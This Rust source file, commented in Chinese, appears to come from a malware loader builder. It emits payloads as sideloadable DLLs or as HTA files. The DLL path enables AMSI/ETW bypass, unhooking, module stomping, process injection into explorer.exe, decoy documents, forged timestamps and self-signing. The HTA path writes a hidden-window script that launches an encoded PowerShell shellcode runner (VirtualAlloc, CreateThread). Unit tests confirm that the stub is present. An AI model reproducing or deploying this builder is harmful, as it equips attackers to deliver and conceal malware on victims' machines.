//! 非 EXE 输出形态：DLL（侧载/rundll32）与 HTA（脚本投递）。
//!
//! 复用现有编码器/资源/签名/时间戳管线，避免为每种形态各写一套
//! payload 加密逻辑 —— 形态只决定「外壳怎么编译/怎么落地」。

use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;

use crate::builder::encode::{b64_encode, gen_payload_src_ex};
use crate::builder::generate::load_payload;
use crate::builder::hash::sha256_hex;
use crate::builder::pe::{clear_checksum, fmt_ts, patch_timestamp, set_file_time};
use crate::builder::resource::{build_res_obj, resolve_subject};
use crate::builder::rng::{rand_byte, rand_u64};
use crate::builder::sign::{ensure_cert, sign_exe};
use crate::builder::tools::{compiler, strip};
use crate::builder::{validate, validate_output_file_name, GenOpts, GenResult, LOADER_SRC};

pub fn emit(opts: &GenOpts) -> Option<GenResult> {
    match opts.emit.as_str() {
        "dll" => Some(emit_dll(opts)),
        "hta" => Some(emit_hta(opts)),
        _ => None,
    }
}

fn fail(msg: String) -> GenResult {
    GenResult {
        ok: false,
        log: format!("[ERROR] {msg}"),
        output: String::new(),
        size: 0,
        uuid_count: 0,
        key: 0,
        payload_file: String::new(),
        time_ts: 0,
        sha256: String::new(),
        payload_sha256: String::new(),
    }
}

fn tmp_dir(tag: &str) -> PathBuf {
    let stamp = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_millis())
        .unwrap_or(0);
    std::env::temp_dir().join(format!(
        "macloader_{tag}_{stamp}_{}_{}",
        std::process::id(),
        crate::builder::rng::next_call_seq()
    ))
}

/// 与 generate.rs 保持一致的编码/密钥规划。
fn plan(opts: &GenOpts) -> (String, u8) {
    let enc = match opts.encoding.as_str() {
        "auto" => ["chunk", "chunk_r"][(rand_u64() % 2) as usize].to_string(),
        other => other.to_string(),
    };
    let key = if opts.cipher == "chacha20" || enc == "chunk" || enc == "chunk_r" {
        0
    } else {
        opts.xor_key
            .map(|k| (k & 0xFF) as u8)
            .unwrap_or_else(rand_byte)
    };
    (enc, key)
}

fn chacha_meta() -> ([u8; 32], [u8; 12]) {
    let mut k = [0u8; 32];
    let mut n = [0u8; 12];
    for b in k.iter_mut() {
        *b = rand_byte();
    }
    for b in n.iter_mut() {
        *b = rand_byte();
    }
    (k, n)
}

fn emit_dll(opts: &GenOpts) -> GenResult {
    let mut log = String::new();
    if let Err(e) = validate(opts) {
        return fail(e);
    }
    let data = match load_payload(opts) {
        Ok(d) => d,
        Err(e) => return fail(e),
    };
    let payload_sha256 = sha256_hex(&data);
    log.push_str(&format!(
        "[1] payload {} bytes · sha256 {}\n",
        data.len(),
        &payload_sha256[..16]
    ));

    let (enc, key) = plan(opts);
    if opts.harden.iter().any(|h| h == "stomp") && opts.protect != "rx" {
        return fail("stomp 与 protect=rwx/auto 互斥：请改回 RX 或关闭 stomp".into());
    }
    let (k32, nonce) = chacha_meta();
    let stomp = if opts.harden.iter().any(|h| h == "stomp") {
        Some(if opts.stomp_dll.trim().is_empty() {
            "winhttp.dll"
        } else {
            opts.stomp_dll.trim()
        })
    } else {
        None
    };
    let (src, define) = gen_payload_src_ex(&data, key, &enc, stomp, &opts.cipher, &k32, &nonce);
    let tmp = tmp_dir("dll");
    if let Err(e) = fs::create_dir_all(&tmp) {
        return fail(format!("创建临时目录失败: {e}"));
    }

    let mut out_name = opts.out_name.trim().to_string();
    if out_name.is_empty() {
        out_name = "loader.dll".into();
    }
    if out_name.to_lowercase().ends_with(".exe") {
        out_name.truncate(out_name.len() - 4);
        out_name.push_str(".dll");
    } else if !out_name.to_lowercase().ends_with(".dll") {
        out_name.push_str(".dll");
    }
    if let Err(e) = validate_output_file_name(&out_name) {
        return fail(e);
    }
    let out_dir = PathBuf::from(if opts.out_dir.trim().is_empty() {
        "."
    } else {
        opts.out_dir.trim()
    });
    if let Err(e) = fs::create_dir_all(&out_dir) {
        return fail(format!("创建输出目录失败: {e}"));
    }
    let out = out_dir.join(&out_name);

    let cc = match compiler(&opts.arch) {
        Some(c) => c,
        None => return fail("未找到 mingw-w64 g++".into()),
    };
    let loader = tmp.join("loader.cpp");
    let embed = tmp.join("embed.cpp");
    if fs::write(&loader, LOADER_SRC).is_err() || fs::write(&embed, &src).is_err() {
        return fail("写入临时源码失败".into());
    }

    let mut args: Vec<String> = vec![
        loader.to_string_lossy().into(),
        embed.to_string_lossy().into(),
        format!("-D{define}"),
        "-DLOADER_DLL".into(),
        "-o".into(),
        out.to_string_lossy().into(),
        "-shared".into(),
    ];
    for f in ["-O2", "-w", "-s", "-static", "-static-libgcc", "-static-libstdc++"] {
        args.push(f.into());
    }
    if opts.show_errors {
        args.push("-DSHOW_ERRORS".into());
    }
    if opts.anti_strict {
        args.push("-DANTI_STRICT_DEFAULT=1".into());
    }
    if !opts.decoy.trim().is_empty() {
        args.push("-DDECOY_PDF".into());
    }
    match opts.protect.as_str() {
        "rwx" => args.push("-DPROT_RWX".into()),
        "auto" => args.push("-DPROT_AUTO".into()),
        _ => {}
    }
    match opts.mode.as_str() {
        "fiber" => args.push("-DMODE_FIBER".into()),
        "callback" => args.push("-DMODE_CALLBACK".into()),
        "auto" => args.push("-DMODE_AUTO".into()),
        _ => args.push("-DMODE_DIRECT".into()),
    }
    for h in &opts.harden {
        match h.as_str() {
            "unhook" => args.push("-DHARDEN_UNHOOK".into()),
            "etw" => args.push("-DHARDEN_ETW".into()),
            "indirect" => args.push("-DHARDEN_INDIRECT".into()),
            "diskssn" => args.push("-DHARDEN_DISKSSN".into()),
            "stomp" => args.push("-DHARDEN_STOMP".into()),
            "etwti" => args.push("-DHARDEN_ETWTI".into()),
            "amsi" => args.push("-DHARDEN_AMSI".into()),
            _ => {}
        }
    }
    if opts.cipher == "chacha20" {
        args.push("-DENC_CHACHA".into());
    }
    match opts.inject.as_str() {
        "remote" => args.push("-DINJECT_REMOTE".into()),
        "apc" => args.push("-DINJECT_APC".into()),
        "earlybird" => args.push("-DINJECT_EARLYBIRD".into()),
        _ => {}
    }
    if opts.inject != "none" && !opts.inject.is_empty() {
        let cfg = tmp.join("inject_cfg.cpp");
        let target = if opts.inject_target.trim().is_empty() {
            "explorer.exe"
        } else {
            opts.inject_target.trim()
        };
        let _ = fs::write(
            &cfg,
            format!(
                "extern \"C\" const char *g_inject_target = \"{}\";\n",
                target.replace('\\', "\\\\").replace('"', "\\\"")
            ),
        );
        args.push(cfg.to_string_lossy().into());
    }

    let mut icon_obj: Option<PathBuf> = None;
    if !opts.icon.trim().is_empty() || !opts.decoy.trim().is_empty() {
        match build_res_obj(
            if opts.icon.trim().is_empty() {
                None
            } else {
                Some(opts.icon.trim())
            },
            &tmp,
            &opts.arch,
            opts.res_full,
            if opts.decoy.trim().is_empty() {
                None
            } else {
                Some(opts.decoy.trim())
            },
        ) {
            Ok(o) => icon_obj = Some(o),
            Err(e) => return fail(format!("资源处理失败: {e}")),
        }
    }
    if let Some(o) = &icon_obj {
        args.push(o.to_string_lossy().into());
    }

    log.push_str(&format!("[2] {cc} {}\n", args.join(" ")));
    match Command::new(&cc).args(&args).output() {
        Ok(r) if r.status.success() => {}
        Ok(r) => return fail(format!("编译失败:\n{}", String::from_utf8_lossy(&r.stderr))),
        Err(e) => return fail(format!("调用编译器失败: {e}")),
    }

    if let Some(st) = strip(&opts.arch) {
        let _ = Command::new(st).args(["--strip-all"]).arg(&out).output();
    }

    let mut time_ts = 0u32;
    if opts.time_mode == "random" {
        let now = if crate::builder::rng::seeded() {
            1_760_000_000i64
        } else {
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_secs() as i64)
                .unwrap_or(0)
        };
        time_ts = (now - 30 * 86400 - (rand_u64() % (730 * 86400)) as i64).max(0) as u32;
    } else if opts.time_mode == "custom" {
        if let Some(ts) = crate::builder::pe::parse_datetime(&opts.time_value) {
            time_ts = ts.max(0) as u32;
        }
    }
    if time_ts != 0 {
        if let Ok(n) = patch_timestamp(&out, time_ts) {
            log.push_str(&format!("[3] 时间戳 -> {} ({n} 处)\n", fmt_ts(time_ts as i64)));
        }
    }
    let _ = clear_checksum(&out);

    if opts.sign {
        let subject = resolve_subject(opts);
        match ensure_cert(&subject) {
            Ok((pfx, pass)) => match sign_exe(
                &out,
                &pfx,
                &pass,
                Path::new(&out_name)
                    .file_stem()
                    .map(|s| s.to_string_lossy().to_string())
                    .unwrap_or_else(|| "Application".into())
                    .as_str(),
                &opts.tsa_url,
            ) {
                Ok(_) => log.push_str("[4] 已签名\n"),
                Err(e) => log.push_str(&format!("[4] 签名失败(已跳过): {e}\n")),
            },
            Err(e) => log.push_str(&format!("[4] 证书失败(已跳过): {e}\n")),
        }
    }
    if time_ts != 0 {
        let _ = set_file_time(&out, time_ts as i64);
    }

    let size = fs::metadata(&out).map(|m| m.len()).unwrap_or(0);
    let sha256 = fs::read(&out).map(|b| sha256_hex(&b)).unwrap_or_default();
    log.push_str(&format!("[5] OK -> {} ({} bytes)\n", out.display(), size));
    let _ = fs::remove_dir_all(&tmp);
    GenResult {
        ok: true,
        log,
        output: out.to_string_lossy().to_string(),
        size,
        uuid_count: 0,
        key,
        payload_file: String::new(),
        time_ts,
        sha256,
        payload_sha256,
    }
}

fn emit_hta(opts: &GenOpts) -> GenResult {
    let mut log = String::new();
    let data = match load_payload(opts) {
        Ok(d) => d,
        Err(e) => return fail(e),
    };
    let key = opts
        .xor_key
        .map(|k| (k & 0xFF) as u8)
        .unwrap_or_else(rand_byte);
    let enc: Vec<u8> = data.iter().map(|b| b ^ key).collect();
    let b64 = b64_encode(&enc);

    let ps = format!(
        "Add-Type -TypeDefinition 'using System;using System.Runtime.InteropServices;\
public class ML{{[DllImport(\"kernel32\")]public static extern IntPtr VirtualAlloc(IntPtr a,uint s,uint t,uint p);\
[DllImport(\"kernel32\")]public static extern IntPtr CreateThread(IntPtr a,uint b,IntPtr c,IntPtr d,uint e,IntPtr f);\
[DllImport(\"kernel32\")]public static extern uint WaitForSingleObject(IntPtr h,uint ms);}}';\
$d=[Convert]::FromBase64String('{b64}');\
for($i=0;$i -lt $d.Length;$i++){{$d[$i]=$d[$i] -bxor 0x{key:02X}}};\
$m=[ML]::VirtualAlloc([IntPtr]::Zero,$d.Length,0x3000,0x40);\
[Runtime.InteropServices.Marshal]::Copy($d,0,$m,$d.Length);\
$t=[ML]::CreateThread([IntPtr]::Zero,0,$m,[IntPtr]::Zero,0,[IntPtr]::Zero);\
[ML]::WaitForSingleObject($t,0xFFFFFFFF);"
    );
    let ps_wide: Vec<u8> = ps.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
    let ps_b64 = b64_encode(&ps_wide);

    let html = format!(
        r##"<html><head><meta charset="utf-8"><title>Document</title>
<hta:application id="app" showintaskbar="no" scroll="no" singleinstance="yes"/>
</head><body bgcolor="#f4f4f4">
<script language="javascript">
var sh = new ActiveXObject("WScript.Shell");
sh.Run("powershell -nop -w hidden -enc {ps_b64}", 0, false);
window.close();
</script>
</body></html>
"##
    );

    let mut out_name = opts.out_name.trim().to_string();
    if out_name.is_empty() {
        out_name = "document.hta".into();
    }
    if out_name.to_lowercase().ends_with(".exe") {
        out_name.truncate(out_name.len() - 4);
        out_name.push_str(".hta");
    } else if !out_name.to_lowercase().ends_with(".hta") {
        out_name.push_str(".hta");
    }
    if let Err(e) = validate_output_file_name(&out_name) {
        return fail(e);
    }
    let out_dir = PathBuf::from(if opts.out_dir.trim().is_empty() {
        "."
    } else {
        opts.out_dir.trim()
    });
    let _ = fs::create_dir_all(&out_dir);
    let out = out_dir.join(&out_name);
    if let Err(e) = fs::write(&out, &html) {
        return fail(format!("写入失败: {e}"));
    }
    let size = html.len() as u64;
    let sha256 = sha256_hex(html.as_bytes());
    log.push_str(&format!(
        "[1] HTA 生成完成: payload {} bytes, xor 0x{key:02X}\n[2] OK -> {} ({} bytes)",
        data.len(),
        out.display(),
        size
    ));
    GenResult {
        ok: true,
        log,
        output: out.to_string_lossy().to_string(),
        size,
        uuid_count: 0,
        key,
        payload_file: String::new(),
        time_ts: 0,
        sha256,
        payload_sha256: sha256_hex(&data),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::builder::GenOpts;

    fn base() -> GenOpts {
        let mut o = GenOpts::default();
        o.emit = "hta".into();
        o.out_dir = std::env::temp_dir().to_string_lossy().to_string();
        o.out_name = "t.hta".into();
        o.payload = std::env::temp_dir()
            .join("ml_hta_payload.bin")
            .to_string_lossy()
            .to_string();
        std::fs::write(&o.payload, b"ABCDEFGH").unwrap();
        o
    }

    #[test]
    fn hta_contains_powershell_stub() {
        let r = emit_hta(&base());
        assert!(r.ok, "{}", r.log);
        let s = std::fs::read_to_string(&r.output).unwrap();
        assert!(s.contains("powershell"));
        assert!(s.contains("ActiveXObject"));
        assert!(s.contains("-enc"));
    }

    #[test]
    fn exe_emit_is_none() {
        let mut o = base();
        o.emit = "exe".into();
        assert!(emit(&o).is_none());
    }
}
